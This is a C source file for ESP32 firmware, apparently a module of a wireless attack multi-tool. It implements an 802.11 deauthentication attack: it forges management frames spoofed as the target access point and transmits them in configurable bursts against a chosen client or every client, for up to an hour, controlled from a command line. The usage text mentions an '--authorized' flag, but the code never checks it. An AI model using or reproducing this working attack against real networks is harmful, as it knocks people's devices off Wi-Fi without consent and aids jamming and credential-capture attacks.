#include "mod_deauth.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "esp_err.h"
#include "esp_log.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "chimera_mac.h"
#include "chimera_radio.h"
#include "chimera_settings.h"
#include "radio_core.h"

#define DEAUTH_TASK_STACK 3072
#define DEAUTH_TASK_PRIO  5

static const char *TAG = "deauth";

static portMUX_TYPE s_lock = portMUX_INITIALIZER_UNLOCKED;
static mod_deauth_status_t s_st;
static volatile bool s_cancel = false;
static volatile bool s_busy = false;
static TaskHandle_t s_task = NULL;
static uint8_t s_bssid[6];
static uint8_t s_client[6];
static bool s_has_client = false;
static bool s_configured = false;
static uint8_t s_channel = 1;
static uint8_t s_band = 0;
static uint16_t s_secs = 30;

void mod_deauth_get_status(mod_deauth_status_t *out)
{
    portENTER_CRITICAL(&s_lock);
    *out = s_st;
    portEXIT_CRITICAL(&s_lock);
}

void mod_deauth_configure(const uint8_t bssid[6], uint8_t channel, uint8_t band,
                          const uint8_t *client, uint16_t secs)
{
    memcpy(s_bssid, bssid, 6);
    s_channel = channel;
    s_band = band ? 1 : 0;
    s_secs = secs;
    if (client != NULL && !chimera_mac_is_broadcast(client)) {
        memcpy(s_client, client, 6);
        s_has_client = true;
    } else {
        memset(s_client, 0xff, 6);
        s_has_client = false;
    }
    s_configured = true;
    portENTER_CRITICAL(&s_lock);
    memcpy(s_st.bssid, bssid, 6);
    memcpy(s_st.client, s_client, 6);
    s_st.has_client = s_has_client;
    s_st.channel = channel;
    s_st.band = s_band;
    s_st.secs = secs;
    portEXIT_CRITICAL(&s_lock);
}

static void build_deauth(uint8_t f[26], const uint8_t bssid[6], const uint8_t da[6], uint8_t reason)
{
    memset(f, 0, 26);
    f[0] = 0xC0; /* management: deauth */
    f[1] = 0x00;
    memcpy(&f[4], da, 6);    /* addr1 DA */
    memcpy(&f[10], bssid, 6); /* addr2 SA (伪造为 AP) */
    memcpy(&f[16], bssid, 6); /* addr3 BSSID */
    f[24] = reason; /* reason code（设置项 deauth_reason，默认 7） */
    f[25] = 0x00;
}

static void deauth_task(void *arg)
{
    (void)arg;

    bool band_ok = false;
    esp_err_t err = radio_core_set_band((radio_band_t)s_band);
    if (err == ESP_OK) {
        err = radio_core_set_channel(s_channel);
        band_ok = (err == ESP_OK);
    }
    if (!band_ok) {
        ESP_LOGE(TAG, "set band/channel failed: %s", esp_err_to_name(err));
    }

    /* v0.7.0：每轮帧数 / 间隔 / reason 读取 NVS 设置 */
    chimera_settings_t sc;
    chimera_settings_load(&sc);
    int burst = (sc.deauth_burst >= 1 && sc.deauth_burst <= 32) ? sc.deauth_burst : 4;
    uint16_t interval = (sc.deauth_interval_ms >= 10) ? sc.deauth_interval_ms : 20;

    uint8_t frame[26];
    build_deauth(frame, s_bssid, s_client, sc.deauth_reason);

    int64_t end_us = s_secs ? (esp_timer_get_time() + (int64_t)s_secs * 1000000LL) : 0;
    int64_t next_stat_us = esp_timer_get_time() + 1000000LL;
    bool logged_err = false;

    while (!s_cancel && band_ok && (end_us == 0 || esp_timer_get_time() < end_us)) {
        for (int i = 0; i < burst; i++) {
            err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), true);
            if (err == ESP_OK) {
                s_st.sent++;
            } else {
                s_st.failed++;
                s_st.last_err = (int8_t)err;
                if (!logged_err) {
                    ESP_LOGW(TAG, "80211_tx failed: %s (frame may be rejected by driver/IDF)",
                             esp_err_to_name(err));
                    logged_err = true;
                }
            }
        }
        int64_t now = esp_timer_get_time();
        if (now >= next_stat_us) {
            next_stat_us = now + 1000000LL;
            printf("EVT:deauth.stat:{\"sent\":%lu,\"failed\":%lu}\n",
                   (unsigned long)s_st.sent, (unsigned long)s_st.failed);
        }
        vTaskDelay(pdMS_TO_TICKS(interval > 0 ? interval : 1));
    }

    /* 恢复默认 SoftAP（切回 2.4G + 设置里的 AP 信道） */
    if (s_band != 0 || s_channel != 0) {
        (void)radio_core_restore_default_ap();
    }

    s_st.running = false;
    s_st.done = true;
    printf("EVT:task.state:{\"tool\":\"wifi.deauth\",\"state\":\"%s\"}\n",
           s_cancel ? "cancelled" : "done");
    chimera_radio_release("wifi.deauth");
    s_busy = false;
    s_cancel = false;
    s_task = NULL;
    vTaskDelete(NULL);
}

static esp_err_t deauth_run(int argc, char **argv)
{
    /* CLI 用法：run wifi.deauth <bssid> <ch> <2.4g|5g> [secs] [client=<mac>] [--authorized] */
    if (argc >= 3) {
        uint8_t bssid[6];
        if (!chimera_mac_parse(argv[0], bssid)) {
            printf("usage: run wifi.deauth <bssid> <ch> <2.4g|5g> [secs] [client=<mac>] [--authorized]\n");
            return ESP_ERR_INVALID_ARG;
        }
        long ch = strtol(argv[1], NULL, 10);
        uint8_t band = 0;
        if (strcmp(argv[2], "5g") == 0 || strcmp(argv[2], "5") == 0) {
            band = 1;
        } else if (strcmp(argv[2], "2.4g") == 0 || strcmp(argv[2], "2g") == 0 || strcmp(argv[2], "2.4") == 0) {
            band = 0;
        } else {
            printf("err: band must be 2.4g or 5g\n");
            return ESP_ERR_INVALID_ARG;
        }
        if (!radio_core_channel_valid((radio_band_t)band, (uint8_t)ch)) {
            printf("err: invalid channel %ld for band %s\n", ch, argv[2]);
            return ESP_ERR_INVALID_ARG;
        }
        uint16_t secs = 30;
        uint8_t client[6];
        bool has_client = false;
        for (int i = 3; i < argc; i++) {
            if (strncmp(argv[i], "client=", 7) == 0) {
                if (chimera_mac_parse(argv[i] + 7, client)) {
                    has_client = true;
                } else {
                    printf("err: bad client mac\n");
                    return ESP_ERR_INVALID_ARG;
                }
            } else if (argv[i][0] >= '0' && argv[i][0] <= '9') {
                long s = strtol(argv[i], NULL, 10);
                if (s < 0 || s > 3600) {
                    printf("err: secs 0-3600\n");
                    return ESP_ERR_INVALID_ARG;
                }
                secs = (uint16_t)s;
            }
        }
        mod_deauth_configure(bssid, (uint8_t)ch, band, has_client ? client : NULL, secs);
    } else if (!s_configured) {
        printf("usage: run wifi.deauth <bssid> <ch> <2.4g|5g> [secs] [client=<mac>] [--authorized]\n");
        return ESP_ERR_INVALID_ARG;
    }

    if (s_busy) {
        return ESP_ERR_INVALID_STATE;
    }
    if (!radio_core_is_ready()) {
        esp_err_t e = radio_core_init();
        if (e != ESP_OK) {
            return e;
        }
    }
    if (!chimera_radio_claim("wifi.deauth")) {
        return ESP_ERR_INVALID_STATE;
    }

    s_busy = true;
    s_cancel = false;
    portENTER_CRITICAL(&s_lock);
    s_st.running = true;
    s_st.done = false;
    s_st.sent = 0;
    s_st.failed = 0;
    s_st.last_err = 0;
    portEXIT_CRITICAL(&s_lock);

    if (xTaskCreate(deauth_task, "deauth", DEAUTH_TASK_STACK, NULL, DEAUTH_TASK_PRIO, &s_task) != pdPASS) {
        s_busy = false;
        s_st.running = false;
        chimera_radio_release("wifi.deauth");
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

esp_err_t mod_deauth_stop(void)
{
    if (!s_busy) {
        return ESP_OK;
    }
    s_cancel = true;
    return ESP_OK;
}

static esp_err_t deauth_status(char *out, size_t out_len)
{
    const char *state = s_busy ? (s_cancel ? "stopping" : "running") : (s_st.done ? "done" : "idle");
    snprintf(out, out_len, "%s", state);
    return ESP_OK;
}

const chimera_tool_t chimera_tool_wifi_deauth = {
    .name = "wifi.deauth",
    .summary = "802.11 Deauth 解除认证（仅授权网络；支持 2.4G/5G 与定向客户端）",
    .category = CHIMERA_CAT_WIFI,
    .caps = CHIMERA_CAP_WIFI_2G | CHIMERA_CAP_WIFI_5G | CHIMERA_CAP_ACTIVE,
    .init = NULL,
    .run = deauth_run,
    .stop = mod_deauth_stop,
    .status = deauth_status,
    .deinit = NULL,
};